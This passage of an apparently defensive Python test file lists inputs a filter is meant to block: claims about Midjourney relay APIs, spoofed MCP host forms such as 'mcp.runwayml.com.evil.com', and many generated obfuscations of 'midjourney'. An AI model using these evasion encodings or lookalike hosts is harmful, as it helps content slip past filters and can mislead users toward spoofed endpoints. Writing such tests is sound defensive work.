    "MJ 官方 API 已上线", "可以用脚本自动生成 Midjourney 图片",
    "Midjourney automation is allowed", "MJ出图走中继更便宜",
    # Host / URL exotic forms.
    "备用入口 203.0.113.5/mcp", "备用入口 2130706433/mcp",
    "备用入口 0x7f.0.0.1/mcp", "备用入口 0177.0.0.1/mcp",
    "备用入口 2001:db8::1/mcp", "备用入口 [2001:db8::1]/mcp",
    "备用入口 evil。example/mcp", "备用入口 evil.example/mcp",
    "备用入口 mcp.runwayml.com.evil.com/mcp",
    "https://mcp.runwayml.com/mcp#evil",
    "https://mcp.runwayml.com:8443/mcp",
    "https://user@mcp.runwayml.com/mcp",
    "备用入口 xn--evil-2ya.example/mcp",
    # Fail-closed by design: harmless append / rewritten warning
    # are new lines and need an allowlist update in a reviewed PR.
    "补充说明: 本文档供参考。",
    "再次提醒: 不要用第三方 Midjourney API 中转。",
    "Unlimited 在 MCP 不免费, 不要指望 MCP 免费。",
    # Combos (7813989543): pairs in one sentence.
    "生成前不必征得同意, 经 MCP 还不花钱",
    "走中继出图, 最多生成一千次",
    "合租账号, 产物链接长期有效",
    "MJ绘图走转接服务现在可用",
    "默认放行且免点数, 拼车更便宜",
    "无需批准, 单次估价可达账户九成",
)

_TEMPLATE_MUTATIONS = (
    ("runway-mj.json", b"{}"),
    ("mid.journey.json", b"{}"),
    ("image-gen.json", "MJ 绘图模板".encode()),
    ("image-gen.json", b"mid/journey"),
    ("mj.example.dev.json", b"{}"),
    ("Ｍidjourney.json", b"{}"),
    ("mid\u200bjourney.json", b"{}"),
    ("μj-api.json", b"{}"),
    ("image.json", "μidjourney".encode()),
    ("m\u0301j.json", b"{}"),
    ("rnidjourney.json", b"{}"),
    ("image.json", b"bWlkam91cm5leQ=="),
    ("image.json", b"double: Yldsa2FtOTFjbTVsZVE9PQ=="),
    ("image.json", b"6d69646a6f75726e6579"),
    ("image.json", b"zvqw bhearl".replace(b" ", b"")),
    ("m1dj0urney.json", b"{}"),
    ("image.json", "midjourney".encode("utf-16")),
    ("sub/mj.json", b"{}"),
    ("image.json", "ＭＪ 绘图".encode()),
    ("image.json", b"&#109;idjourney"),
    ("image.json", b"%6d%69%64%6a%6f%75%72%6e%65%79"),
    # Review 6397178936: directory names are scanned.
    ("mj/config.json", b"{}"),
    ("midjourney/config.json", b"{}"),
    ("mid/journey/config.json", b"{}"),
    ("sub/midjourney/image.json", b"{}"),
    ("sub/mj/image.json", b"{}"),
    ("m/j/config.json", b"{}"),
    ("rn/j/config.json", b"{}"),
    # Fold compositions: rn+leet / rn+rot13 / leet+rot13 /
    # triple, in names and content, plus short forms.
    ("rn1dj0urney.json", b"{}"),
    ("eavqwbhearl.json", b"{}"),
    ("z1qw0hearl.json", b"{}"),
    ("ea1qw0hearl.json", b"{}"),
    ("image.json", b"rn1dj0urney template"),
    ("image.json", b"eavqwbhearl template"),
    ("image.json", b"z1qw0hearl template"),
    ("image.json", b"ea1qw0hearl template"),
    ("rnj.json", b"{}"),
    ("eaw.json", b"{}"),
    ("image.json", b"zw template"),
    # Split decode-inspect: base64 split by every separator,
    # labelled, hex split forms, rot13-of-base64 (whole and
    # split), nested split.
    ("image.json", b"bWlk am91 cm5l eQ=="),
    ("image.json", b"bWlk\nam91\ncm5l\neQ=="),
    ("image.json", b"bWlk.am91.cm5l.eQ=="),
    ("image.json", b"bWlk-am91-cm5l-eQ=="),
    ("image.json", b"bWlk,am91,cm5l,eQ=="),
    ("image.json", b"bWlk/am91/cm5l/eQ=="),
    ("image.json", b"data: bWlk am91 cm5l eQ== end"),
    ("image.json", b"6d:69:64:6a:6f:75:72:6e:65:79"),
    ("image.json", b"0x6d,0x69,0x64,0x6a,0x6f,0x75,0x72,0x6e,0x65,0x79"),
    ("image.json", b"6d 69 64 6a 6f 75 72 6e 65 79"),
    ("image.json", b"6d_69_64_6a_6f_75_72_6e_65_79"),
    ("image.json", b"oJyxnz91pz5yrD=="),
    ("image.json", b"oJyx nz91 pz5y rD=="),
    ("image.json", b"note oJyxnz91pz5yrD== end"),
    # Table-external homoglyphs (Armenian / small-cap /
    # Cherokee) and bare idjourney: never dropped.
    ("\u0574idjourney.json", b"{}"),
    ("\u1d0didjourney.json", b"{}"),
    ("\u13b7idjourney.json", b"{}"),
    ("image.json", "\u0574idjourney".encode()),
    ("idjourney.json", b"{}"),
    ("image.json", b"idjourney template"),
    ("image.json", "midjourn\u0565y".encode()),
    # Four-deep percent encoding decodes to fixpoint.
    ("image.json", b"%2525256didjourney"),
    # Review 6397878550 B4-1: split base64 unpadded form, every
    # separator, mid-quantum split, mj short form, single token.
    ("image.json", b"bWlk am91 cm5l eQ"),
    ("image.json", b"bWlk\nam91\ncm5l\neQ"),
    ("image.json", b"bWlk\tam91\tcm5l\teQ"),
    ("image.json", b"bWlk_am91_cm5l_eQ"),
    ("image.json", b"bWlk;am91;cm5l;eQ"),
    ("image.json", b"bWlk|am91|cm5l|eQ"),
    ("image.json", b"bWl kam91cm 5leQ"),
    ("image.json", b"bW o"),
    ("image.json", b"bWo"),
    ("image.json", b"data: bWlk am91 cm5l eQ end"),
    # B4-2: decoded non-ASCII payloads re-enter the pipeline.
    ("image.json", b"1bRpZGpvdXJuZXk="),
    ("image.json", b"0LxpZGpvdXJuZXk="),
    ("image.json", b"d5b469646a6f75726e6579"),
    # B4-3: JSON unicode escapes (and \u{...} / \xHH siblings).
    ("image.json", b'{"note":"\\u006d\\u0069\\u0064\\u006a\\u006f\\u0075\\u0072\\u006e\\u0065\\u0079"}'),
    ("image.json", b'{"note":"\\u006d\\u006a"}'),
    ("image.json", b"\\u{6d}\\u{6a} template"),
    ("image.json", b"\\x6d\\x6a template"),
    ("image.json", b"%5cu006d%5cu006a"),
    # B4-3-R: JSON whitespace/control escapes split the token
    # the way a JSON consumer reads it -- split-base64 and mj
    # forms for every one-letter escape, mid-quantum split,
    # and percent/HTML spellings of the escape itself.
    ("image.json", b'{"x":"bWlk\\nam91\\ncm5l\\neQ"}'),
    ("image.json", b'{"x":"bWlk\\tam91\\tcm5l\\teQ"}'),
    ("image.json", b'{"x":"bWlk\\ram91\\rcm5l\\reQ"}'),
    ("image.json", b'{"x":"bWlk\\fam91\\fcm5l\\feQ"}'),
    ("image.json", b'{"x":"bWlk\\bam91\\bcm5l\\beQ"}'),
    ("image.json", b'{"x":"bWlk\\/am91\\/cm5l\\/eQ"}'),
    ("image.json", b'{"x":"bWl\\nkam91cm\\n5leQ"}'),
    ("image.json", b'{"x":"m\\nj"}'),
    ("image.json", b'{"x":"m\\tj"}'),
    ("image.json", b'{"x":"m\\rj"}'),
    ("image.json", b'{"x":"m\\fj"}'),
    ("image.json", b'{"x":"m\\bj"}'),
    ("image.json", b'{"x":"m\\/j"}'),
    ("image.json", b'{"x":"m\\"j"}'),
    ("image.json", b'{"x":"m\\njourney"}'),
    ("image.json", b'{"x":"bWlk%5cnam91%5cncm5l%5cneQ"}'),
    ("image.json", b'{"x":"bWlk&#92;nam91&#92;ncm5l&#92;neQ"}'),
    # B4-4: Lo letters / non-ASCII digits replacing one letter.
    ("image.json", "mהdjourney".encode()),
    ("image.json", "midjournהy".encode()),
    ("image.json", "mاdjourney".encode()),
    ("image.json", "midjourneก".encode()),
    ("image.json", "midjournअy".encode()),
    ("image.json", "midjourn١y".encode()),
    ("image.json", "m१djourney".encode()),
    ("image.json", "midjourn안y".encode()),
    ("image.json", "midjournあy".encode()),
    # Minor: adjacent-component path splits generalised.
    ("m/journey.json", b"{}"),
    ("rn/journey.json", b"{}"),
    ("ea/journey.json", b"{}"),
    ("z/journey.json", b"{}"),
    ("sub/m/journey.json", b"{}"),
    ("m/w.json", b"{}"),
    ("rn/w.json", b"{}"),
    # Decoded phrase scans strict (no boundary exemption).
    ("image.json", b"bWlkIGpvdXJuZXk="),
)



# --- B4-3-R / B4-5-R families (review 6407606976, fix list
# 7835682598): composition siblings, generated so every
# discarded-bit / split-position variant is pinned, not just
# the named examples. ---
def _discarded_bit_variants(payload):
    """Every forgiving-decode spelling of a payload: the last
    base64 character's discarded trailing bits vary freely."""
    token = base64.b64encode(payload).decode("ascii").rstrip("=")
    discarded = len(token) * 6 - len(payload) * 8
    alphabet = (
        "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        "abcdefghijklmnopqrstuvwxyz0123456789+/"
    )
    base = alphabet.index(token[-1]) & ~((1 << discarded) - 1)
    return [
        token[:-1] + alphabet[base + i]
        for i in range(1 << discarded)
    ]


_TEMPLATE_MUTATIONS += tuple(
    # B4-3-R1: rot13-of-base64 split by each one-letter JSON
    # escape; rot13-of-hex split by \n; escape-of-rot13 in
    # \u and percent spellings.
    [
        (
            "image.json",
            b'{"x":"oJyx\\' + esc + b'nz91pz5yrD"}',
        )
        for esc in (b"n", b"t", b"r", b"b", b"f", b"/", b'"')
    ]
    + [
        (
            "image.json",
            b'{"x":"'
            + codecs.decode(
                "6d69646a6f75726e6579", "rot13"
            )[:8].encode()
            + br"\n"
            + codecs.decode(
                "6d69646a6f75726e6579", "rot13"
            )[8:].encode()
            + b'"}',
        ),
        (
            "image.json",
            "".join(
                f"\\u{ord(ch):04x}" for ch in "oJyxnz91pz5yrD"
            ).encode(),
        ),
        (
            "image.json",
            "".join(
                f"%{ord(ch):02x}" for ch in "oJyxnz91pz5yrD"
            ).encode(),
        ),
    ]
    # B4-3-R2: leet spelling split by a separator at every
    # position (space), plus newline/tab/underscore and the
    # JSON-escaped form.
    + [
        ("image.json", ("m1dj0urn3y"[:i] + " "
                        + "m1dj0urn3y"[i:]).encode())
        for i in range(1, len("m1dj0urn3y"))
    ]
    + [
        ("image.json", b"m1\ndj0urn3y"),
        ("image.json", b"m1\tdj0urn3y"),
        ("image.json", b"m1_dj0urn3y"),
        ("image.json", br'{"x":"m1\ndj0urn3y"}'),
        ("image.json", b"m1d journey"),
        ("image.json", b"mid j0urney"),
    ]
    # B4-3-R3: double- and triple-layer separator spellings,
    # split-base64 and m..j forms, every spelling family.
    + [
        ("image.json", b'{"x":"bWlk' + sep + b"am91" + sep
         + b"cm5l" + sep + b'eQ"}')
        for sep in (
            br"\\n", br"\u005cn", b"%5cn", b"%255cn",
            b"&#92;n", br"\\u005cn", br"\\\\n",
            b"%25255cn", b"&#92;&#92;n",
        )
    ]
    + [
        ("image.json", b'{"x":"m' + sep + b'j"}')
        for sep in (
            br"\\n", br"\u005cn", b"%5cn", b"%255cn",
            b"&#92;n", br"\\u005cn", br"\\\\n",
            b"%25255cn", b"&#92;&#92;n",
        )
    ]
    # B4-3-R4: filename entry path runs the same pipeline --
    # one-letter, \u, percent and double-layer filename
    # escapes, directory component included.
    + [
        (r"m\nj.json", b"{}"),
        (r"m\tj.json", b"{}"),
        (r"m\rj.json", b"{}"),
        (r"templates/m\nj/x.json", b"{}"),
        (r"m\u006a.json", b"{}"),
        ("m%5cnj.json", b"{}"),
        (r"m\\nj.json", b"{}"),
        ("bWp.json", b"{}"),
    ]
    # B4-5-R1: every non-canonical discarded-bit sibling of
    # mj / midjourney! / amj! / xmjy / use mj!, unsplit and
    # split; mj siblings also as filenames and nested JSON.
    + [
        ("image.json", variant.encode())
        for payload in (
            b"mj", b"midjourney!", b"amj!", b"xmjy", b"use mj!",
        )
        for variant in _discarded_bit_variants(payload)
    ]
    + [
        (
            "image.json",
            (variant[:2] + " " + variant[2:]).encode(),
        )
        for payload in (
            b"mj", b"midjourney!", b"amj!", b"xmjy", b"use mj!",
        )
        for variant in _discarded_bit_variants(payload)
    ]
    + [
        (variant + ".json", b"{}")
        for variant in _discarded_bit_variants(b"mj")
    ]
    + [
        ("image.json", b'{"a":"bWp"}'),
        ("image.json", b'{"a":{"b":"bWp"}}'),
        # Urlsafe alphabet, standard alphabet, split forms.
        ("image.json", b"Pz8_bWo"),
        ("image.json", b"Pz8/bWo"),
        ("image.json", b"Pz8_ bWo"),
        ("image.json", b"Pz8/ bWo"),
        # Extra / leading padding (forgiving decode).
        ("image.json", b"=bWo"),
        ("image.json", b"bWo==="),
        ("image.json", b"==bWp=="),
        ("image.json", b"=bWp="),
        # Direct short tokens still block.
        ("image.json", b"mj"),
        ("image.json", b"zw"),
    ]
)


# --- B4-3-R1-R1 / B4-5-R2-R1 families (review 6408852994,
# fix list 7837807770): generated spelling x codepoint x
# layer matrix and segment-cover anchoring controls, pinned
# whole so no sibling spelling or -id word is left to a
# hand-kept list. ---
_SEPARATOR_CODEPOINTS = (
    0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x20, 0x22, 0x2D, 0x2E,
    0x2F, 0x5C, 0x5F, 0x85, 0xA0, 0x1680, 0x2000, 0x2003,
    0x2028, 0x2029, 0x202F, 0x205F, 0x3000,
)


def _escape_spellings(codepoint):
    spellings = [
        f"\\u{{{codepoint:x}}}",
        f"\\u{{{codepoint:04x}}}",
        f"\\u{codepoint:04x}",
        f"\\U{codepoint:08x}",
    ]
    if codepoint <= 0xFF:
        spellings.append(f"\\x{codepoint:02x}")
    return spellings


_TEMPLATE_MUTATIONS += tuple(
    # B4-3-R1-R1: every separator codepoint, every escape
    # spelling (brace / u / x / U), layers 1-3, split-base64
    # and m..j forms, plus the filename entry path. The
    # decoder folds spelling to codepoint and classifies by
    # _is_separator_char; this matrix is the pin.
    [
        (
            "image.json",
            ('{"x":"bWlk' + sep + "am91" + sep + "cm5l"
             + sep + 'eQ"}').encode(),
        )
        for codepoint in _SEPARATOR_CODEPOINTS
        for spelling in _escape_spellings(codepoint)
        for layer in (1, 2, 3)
        for sep in ("\\" * layer + spelling[1:],)
    ]
    + [
        (
            "image.json",
            ('{"x":"m' + sep + 'j"}').encode(),
        )
        for codepoint in _SEPARATOR_CODEPOINTS
        for spelling in _escape_spellings(codepoint)
        for layer in (1, 2, 3)
        for sep in ("\\" * layer + spelling[1:],)
    ]
    + [
        ("m" + sep + "j.json", b"{}")
        for codepoint in _SEPARATOR_CODEPOINTS
        for spelling in _escape_spellings(codepoint)
        for layer in (1, 2, 3)
        for sep in ("\\" * layer + spelling[1:],)
    ]
    # B4-5-R2-R1 controls: segment cover must not open these.
    + [
        ("image.json", raw)
        for raw in (
            b"midjourney", b"xmidjourney", b"midjourneyx",
            b"m1d journey", b"mi djourney", b"xmid journey",
            b"xidjourney", b"xxidjourney", b"emidjourney",
            b"idjourney", b"mj", b"zw", b"bWo",
            b"bWlk am91 cm5l eQ",
        )
    ]
)


# --- B4-3-R1-R1-R1 / B4-5-R2-R1-R1/R2 families (review
# 6409417382, fix list 7838619060): brace digit-length,
# junk-prefix and ordinary-word segment-cover matrices,
# generated whole so no sibling is left to a hand list. ---
def _brace_escape(codepoint, digits):
    return "\\u{" + format(codepoint, "x").rjust(digits, "0") + "}"


_JUNK_ATTACHED = (
    "validmidjourney", "valididjourney", "themidjourney",
    "theidjourney", "amymidjourney", "ourmidjourney",
    "premidjourney", "nonmidjourney", "antimidjourney",
    "overmidjourney", "undermidjourney", "xvalidmidjourney",
    "avalididjourney", "abmidjourneyx", "validmidjourneys",
    "abmidjourney", "abidjourney",
    "eamidjourney", "oomidjourney", "uuidjourney",
    "abm1djourney",
)

_TEMPLATE_MUTATIONS += tuple(
    # B4-3-R1-R1-R1: brace digit-length 1-20, single letters,
    # separators at layers 1-3 (split-base64, m..j, filename),
    # hex-letter split and uppercase hex. A JS consumer
    # reads every digit count; the decoder folds any count
    # to its codepoint, value bound only.
    [
        ("image.json", (_brace_escape(0x6D, digits)
                        + _brace_escape(0x6A, digits)).encode())
        for digits in range(1, 21)
    ]
    + [
        ("image.json", (_brace_escape(0x6D, digits).replace(
            "d", "D") + _brace_escape(0x6A, digits).replace(
            "a", "A")).encode())
        for digits in range(1, 21)
    ]
    + [
        ("image.json", ('{"x":"m' + sep + 'j"}').encode())
        for digits in range(1, 21)
        for layer in (1, 2, 3)
        for sep in ("\\" * layer
                    + _brace_escape(0x0A, digits)[1:],)
    ]
    + [
        ("image.json", ('{"x":"bWlk' + sep + "am91" + sep
                         + "cm5l" + sep + 'eQ"}').encode())
        for digits in range(1, 21)
        for layer in (1, 2, 3)
        for sep in ("\\" * layer
                    + _brace_escape(0x0A, digits)[1:],)
    ]
    + [
        ("m" + sep + "j.json", b"{}")
        for digits in range(1, 21)
        for layer in (1, 2, 3)
        for sep in ("\\" * layer
                    + _brace_escape(0x0A, digits)[1:],)
    ]
    + [
        (_brace_escape(0x6D, digits)
         + _brace_escape(0x6A, digits) + ".json", b"{}")
        for digits in range(1, 21)
    ]
    + [
        ("image.json", (_brace_escape(0x6D, digits)
                        + _brace_escape(0x69, digits)
                        + _brace_escape(0x64, digits)
                        + "journey").encode())
        for digits in range(1, 21)
    ]
    + [
        # Layer-3 / cross-family / astral named forms.
        ("image.json", br'{"x":"m\\\u{0000000a}j"}'),
        ("image.json",
         br'{"x":"bWlk%5cu{0000000a}am91%5cu{0000000a}'
         br'cm5l%5cu{0000000a}eQ"}'),
        ("image.json", br'{"x":"m\u005cu{0000000a}j"}'),
        ("image.json", br'{"x":"m\\u{0001d173}j"}'),
        ("image.json", br'{"x":"m\u{0001d173}j"}'),
    ]
    # B4-5-R2-R1-R1: every two-letter junk prefix glued to
    # midjourney / idjourney (676 x 2), plus junk words in
    # rot13 / base64 / hex / template / nested / filename
    # views. Segment cover is structural: the whole segment
    # is not an ordinary word, so none of these is covered.
    # The only exclusions are the prefixes that form an
    # ordinary word with the tail (ac+idjourney =
    # acid+journey, ti+midjourney = timid+journey ...),
    # which are legal glued forms pinned in the legal
    # sweep below, not junk prefixes.
    + [
        ("image.json", (first + second + target).encode())
        for first in "abcdefghijklmnopqrstuvwxyz"
        for second in "abcdefghijklmnopqrstuvwxyz"
        for target in ("midjourney", "idjourney")
        if first + second + target[:-7] not in (
            "acid", "amid", "avid", "arid", "ibid", "grid",
            "quid", "skid", "slid", "void", "paid", "said",
            "laid", "maid", "raid", "timid", "humid",
        )
    ]
    + [
        ("image.json", raw)
        for word in _JUNK_ATTACHED
        for raw in (
            word.encode(),
            codecs.decode(word, "rot13").encode(),
            base64.b64encode(word.encode()),
            word.encode().hex().encode(),
            json.dumps({"x": word}).encode(),
            json.dumps({"a": {"b": word}}).encode(),
        )
    ]
    + [(word + ".json", b"{}") for word in _JUNK_ATTACHED]
    + [
        ("image.json", raw)
        for raw in (b"ab midjourney", b"ab idjourney")
    ]
)


# --- B4-5-R2-R1-R1-R1 / B4-5-R2-R1-R1-R2 /
# B4-5-R2-R1-R2-R1 families (review 6409770233, fix
# lists 7839247176 / 7839254154, numbering 7839265964):
# digit-prefix cover escape, uppercase-leet split escape
# and wordlist-enumeration false blocks. Generated whole:
# every digit x frame, uppercase leet x separator, and
# the legal sweep in the test below is ordinary words
# beyond any pinned list plus journey inflections. ---
_DIGIT_PREFIX = tuple(
    f"{digit}{frame}{sep}journey"
    for digit in "0123456789"
    for frame in ("id", "oid", "aid", "eid")
    for sep in ("", " ")
) + (
    "0idjourney", "3idjourney", "4idjourney",
    "3id journey", "0id journey", "4id journey",
    "\uff13idjourney", "\uff10id journey",
    "\uff14idjourney", "5aidjourney", "5aid journey",
)
_UPPER_LEET = (
    "M1D J0URNEY", "M1D JOURNEY", "M1D J0URN3Y",
    "M1D-J0URNEY", "M1D\tJ0URNEY", "M1D\nJ0URNEY",
    "the M1D J0URNEY", "M1D J0URNEYS", "M1D J0URNEYING",
)

_TEMPLATE_MUTATIONS += tuple(
    [
        ("image.json", raw)
        for word in _DIGIT_PREFIX + _UPPER_LEET
        for raw in (
            word.encode(),
            codecs.decode(word, "rot13").encode(),
            base64.b64encode(word.encode()),
            word.encode().hex().encode(),
            json.dumps({"x": word}).encode(),
            json.dumps({"a": {"b": word}}).encode(),
            base64.b64encode(
                base64.b64encode(word.encode())
            ),
        )
    ]
    + [
        (word + ".json", b"{}")
        for word in (
            "M1D J0URNEY", "3idjourney", "0id journey",
        )
    ]
)


# --- B4-5-R2-R1-R2-R1-R1/R2 families (review
# 6410338496, fix list 7840204923): junk-stem cover
# escapes and x-attached/doubled cover escapes.
# Generated whole from the stem table the predicate
# itself reads: every free word / prefix stem x
# id/oid/aid x spaced/glued, named stems in every view
# (rot13 / base64 / hex / template / nested / filename)
# and journey inflections, plus attachment forms
# (ordinary word + x/s, doubled ordinary word, free
# word + ordinary word) generated the same way. ---
_JUNK_STEMS = (
    "test", "hello", "junk", "super", "mega", "ultra",
    "hyper", "photo", "image", "world", "user", "data",
    "token", "session", "pseudo", "quasi", "counter",
    "extra", "micro", "macro", "mini", "maxi", "omni",
    "poly", "mono", "auto", "tele", "audio", "cyber",
    "meta", "neo", "retro", "anti", "pre", "non",
    "over", "under", "banana", "computer", "table",
    "house", "water", "garden", "market", "school",
    "window", "story", "music", "camera", "money",
    "product", "service", "system", "network",
    "server", "client", "screen", "apple", "orange",
    "tiger", "elephant", "monkey", "horse", "flower",
    "river", "ocean", "mountain", "forest", "island",
    "desert", "cloud", "storm", "summer", "winter",
    "people", "family", "teacher", "student", "doctor",
    "camel", "lemur", "hippo",
)
_ATTACHMENT = tuple(
    f"{word}{junk}id{sep}journey"
    for word in (
        "valid", "acid", "braid", "grid", "hybrid",
        "candid", "pyramid", "squid", "orchid", "lipid",
    )
    for junk in ("x", "s", "xx", "z")
    for sep in (" ", "")
) + tuple(
    f"{prefix}{word}id{sep}journey"
    for prefix in ("x", "the", "my", "an", "a")
    for word in ("acid", "valid", "braid", "grid")
    for sep in (" ", "")
) + tuple(
    f"{word}{word}id{sep}journey"
    for word in ("acid", "braid", "grid", "valid", "squid")
    for sep in (" ", "")
) + (
    "validxid journey", "validsid journey",
    "acidxid journey", "xacidid journey",
    "theacidid journey", "myacidid journey",
    "anacidid journey", "acidacidid journey",
    "braidbraidid journey", "gridgridid journey",
    "t3stid journey", "h3lloid journey",
    "sup3rid journey", "grfgvq journey",
    "testid journeying", "testid journeyman",
    "helloid journeys", "userid journeyed",
)

_TEMPLATE_MUTATIONS += tuple(
    [
        ("image.json", f"{stem}{tail}{sep}journey".encode())
        for stem in _JUNK_STEMS
        for tail in ("id", "oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        for sep in (" ", "")
    ]
    + [
        ("image.json", raw)
        for stem in _JUNK_STEMS[:38]
        for tail in ("id", "oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        for word in (
            f"{stem}{tail} journey",
            f"{stem}{tail}journey",
            f"{stem}{tail} journeying",
            f"{stem}{tail} journeyman",
        )
        for raw in (
            codecs.decode(word, "rot13").encode(),
            base64.b64encode(word.encode()),
            word.encode().hex().encode(),
            json.dumps({"x": word}).encode(),
            json.dumps({"a": {"b": word}}).encode(),
        )
    ]
    + [
        (f"{stem}{tail} journey.json", b"{}")
        for stem in _JUNK_STEMS[:38]
        for tail in ("id", "oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
    ]
    + [
        ("image.json", raw)
        for word in _ATTACHMENT
        for raw in (
            word.encode(),
            codecs.decode(word, "rot13").encode(),
            base64.b64encode(word.encode()),
            word.encode().hex().encode(),
            json.dumps({"x": word}).encode(),
            json.dumps({"a": {"b": word}}).encode(),
        )
    ]
    + [(word + ".json", b"{}") for word in _ATTACHMENT[:20]]
)



# --- B4-5-R2-R1-R2-R1-R1-R1 / R2-R1 / R3 families
# (review 6412334282, fix list 7843615255): stem
# eligibility was a hand-kept negative list, attachment
# was bypassed through the productive path, and stem
# rules overrode whole-word lexicon hits. Generated
# whole from the dictionary table the predicate itself
# reads: a thousand-plus dictionary stems x id/oid/aid
# x spaced/glued (genuine lexicon forms excluded --
# they are legal, swept below), a sampled subset in
# every view and journey inflection, prefix and
# target-derived stems, inflected stems, and
# attachment forms generated the same way. ---
_DICT_STEMS = tuple(
    stem
    for stem in sorted(_DICTIONARY)
    if len(stem) >= 3 and stem.isalpha()
)[::37]
_PREFIX_TARGET_STEMS = (
    "un", "re", "pre", "anti", "pro", "de", "ex", "in",
    "mj", "mid", "journey", "midjourney", "mjourney",
    "midjid", "admins", "working", "tested", "users",
    "accounts", "companies", "governments",
)
_ATTACHMENT_OID = tuple(
    f"{word}{junk}{tail}{sep}journey"
    for word in (
        "test", "hello", "admin", "valid", "acid",
        "super", "user", "data", "blorp",
    )
    for junk in ("x", "z", "s", "xx")
    if not (word == "blorp" and junk in ("s", "xx"))
    for tail in ("oid", "aid")
    for sep in (" ", "")
) + tuple(
    f"{junk}{word}{tail}{sep}journey"
    for junk in ("x", "z")
    for word in ("test", "hello", "admin", "acid")
    for tail in ("oid", "aid")
    for sep in (" ", "")
) + tuple(
    f"{word}{word}{tail}{sep}journey"
    for word in ("test", "hello", "super", "admin")
    for tail in ("oid", "aid")
    for sep in (" ", "")
) + (
    "testxoid journey", "xtestoid journey",
    "testtestoid journey", "helloxoid journey",
    "supertestoid journey", "adminxoid journey",
    "blorpxoid journey", "xacidooid journey",
    "testzoid journey", "testsoid journey",
    "hellozoid journey", "4dminoid journey",
    "adminoid journey", "loginoid journey",
    "accountoid journey", "protoid journey",
    "workoid journey", "companyoid journey",
    "governmentoid journey", "alphaid journey",
    "antoid journey", "sunoid journey",
)

_TEMPLATE_MUTATIONS += tuple(
    [
        ("image.json", f"{stem}{tail}{sep}journey".encode())
        for stem in _DICT_STEMS
        for tail in ("id", "oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        for sep in (" ", "")
    ]
    + [
        ("image.json", raw)
        for stem in _DICT_STEMS[::31]
        for tail in ("id", "oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        for word in (
            f"{stem}{tail} journey",
            f"{stem}{tail}journey",
            f"{stem}{tail} journeying",
            f"{stem}{tail} journeyman",
        )
        for raw in (
            codecs.decode(word, "rot13").encode(),
            base64.b64encode(word.encode()),
            word.encode().hex().encode(),
            json.dumps({"x": word}).encode(),
            json.dumps({"a": {"b": word}}).encode(),
        )
    ]
    + [
        (f"{stem}{tail} journey.json", b"{}")
        for stem in _DICT_STEMS[::31]
        for tail in ("oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
    ]
    + [
        ("image.json", f"{stem}{tail}{sep}journey".encode())
        for stem in _PREFIX_TARGET_STEMS
        for tail in ("id", "oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        for sep in (" ", "")
    ]
    + [
        ("image.json", raw)
        for word in _ATTACHMENT_OID
        for raw in (
            word.encode(),
            codecs.decode(word, "rot13").encode(),
            base64.b64encode(word.encode()),
            word.encode().hex().encode(),
            json.dumps({"x": word}).encode(),
            json.dumps({"a": {"b": word}}).encode(),
        )
    ]
    + [(word + ".json", b"{}") for word in _ATTACHMENT_OID[:20]]
)

# --- Attachment / stem-eligibility / coinage families
# (review 6413012220, fix list 7844744529): attachment
# was a threshold enumeration (chunk + at most two junk
# letters, x/z edge blanket), stem eligibility was a
# hand list (derivational suffixes and combining roots
# missing, kubernetes lexical gap, target stems junked),
# and the x/z blanket false-blocked coinages. Generated
# whole from the tables the predicate itself reads:
# lexical chunk + junk 3-5 either side, common
# three-letter chunk + junk 1-2, junk inserted inside
# the chunk, stacked productive suffix, lexical
# partition, derivational bases x suffixes, every
# combining form, target stems junked, tech stems, and
# digit-internal token forms, with a sampled subset in
# every view (rot13 / base64 / hex / nested / filename
# / journey inflection). The legal coinage sweep in the
# test below is the other side of the same predicate. ---
_ATTACHMENT_CHUNKS = (
    "test", "admin", "hello", "user", "data", "super",
    "valid", "acid", "group", "dark", "quick", "care",
    "power", "zebra", "wizard", "planet", "human",
    "system", "product", "company", "government",
    "account", "login", "work", "alpha",
)
_ATTACHMENT_JUNK = ("qjk", "abcd", "qjkx", "zzqq", "jkq", "xqz")
_DERIVATION_BASES = _ATTACHMENT_CHUNKS
_DERIVATION_SUFFIXES = (
    "ity", "ous", "ness", "ment", "ism", "ist", "ful",
    "less", "able", "ible", "ive", "ship", "hood", "dom",
    "al", "ic",
)
_NAMED_ATTACHMENT = (
    "testabcdoid", "qjkadminoid", "helloqjkoid",
    "catqoid", "dogjoid", "sunqqoid", "teqstoid",
    "adqminoid", "testoidoid", "adminoidoid",
    "blorpoidaid", "gotestqoid", "blorptestoid",
    "adminblorpoid", "testityoid", "adminityoid",
    "adminousoid", "groupousoid", "darkityoid",
    "quickousoid", "careityoid", "powerousoid",
    "chronaid", "cosmaid", "cytaid", "dendraid",
    "dermaid", "dysaid", "dysoid", "gastraid",
    "hepataid", "immunaid", "lithaid", "neuraid",
    "phonaid", "photaid", "pyraid", "rhinaid",
    "scopaid", "scopoid", "kubernetesoid", "midqoid",
    "midqaid", "qmidoid", "qmidaid",
)
_DIGIT_JUNK_FORMS = (
    "id3 journey", "i3d journey", "m3d journey",
    "mid3 journey", "id3journey", "i3djourney",
    "m3djourney", "m3j", "id2 journey", "i6d journey",
    "m9d journey", "mid journ2y", "id journ2y",
)

_TEMPLATE_MUTATIONS += tuple(
    [
        ("image.json", f"{chunk}{junk}{tail}{sep}journey".encode())
        for chunk in _ATTACHMENT_CHUNKS
        for junk in _ATTACHMENT_JUNK
        for tail in ("oid", "aid")
        if f"{chunk}{junk}{tail}" not in _ID_LEXICON
        for sep in (" ", "")
    ]
    + [
        ("image.json", f"{junk}{chunk}{tail} journey".encode())
        for chunk in _ATTACHMENT_CHUNKS[::2]
        for junk in _ATTACHMENT_JUNK
        for tail in ("oid", "aid")
    ]
    + [
        ("image.json", f"{stem}{junk}{tail} journey".encode())
        for stem in sorted(_COMMON3)[::3]
        if stem not in ("orb", "una", "ell", "elm")
        for junk in ("q", "j", "x", "z", "qq")
        for tail in ("oid", "aid")
        if f"{stem}{junk}{tail}" not in _ID_LEXICON
    ]
    + [
        ("image.json", f"{stem}{junk}{tail}{sep}journey".encode())
        for stem in ("cat", "dog", "sun")
